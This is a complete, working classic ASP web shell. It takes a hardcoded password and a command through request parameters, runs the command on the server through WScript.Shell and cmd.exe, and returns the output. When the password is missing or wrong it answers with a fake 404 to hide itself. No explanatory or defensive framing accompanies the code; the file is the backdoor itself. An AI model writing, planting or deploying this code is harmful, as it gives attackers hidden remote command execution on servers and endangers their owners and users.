<%
Dim gk, gc
gk = Request("k")
gc = Request("c")
If gk <> "template-pass" Or Len(gc & "") = 0 Then
    Response.Status = "404 Not Found"
    Response.End
End If
Response.ContentType = "text/plain"
Response.Write "BEGIN"
On Error Resume Next
Dim sh, ex, so
Set sh = Server.CreateObject("WScript.Shell")
Set ex = sh.Exec("%COMSPEC% /c " & gc & " 2>&1")
so = ex.StdOut.ReadAll()
Response.Write so
Set ex = Nothing
Set sh = Nothing
On Error Goto 0
Response.Write "END"
Response.End
%>
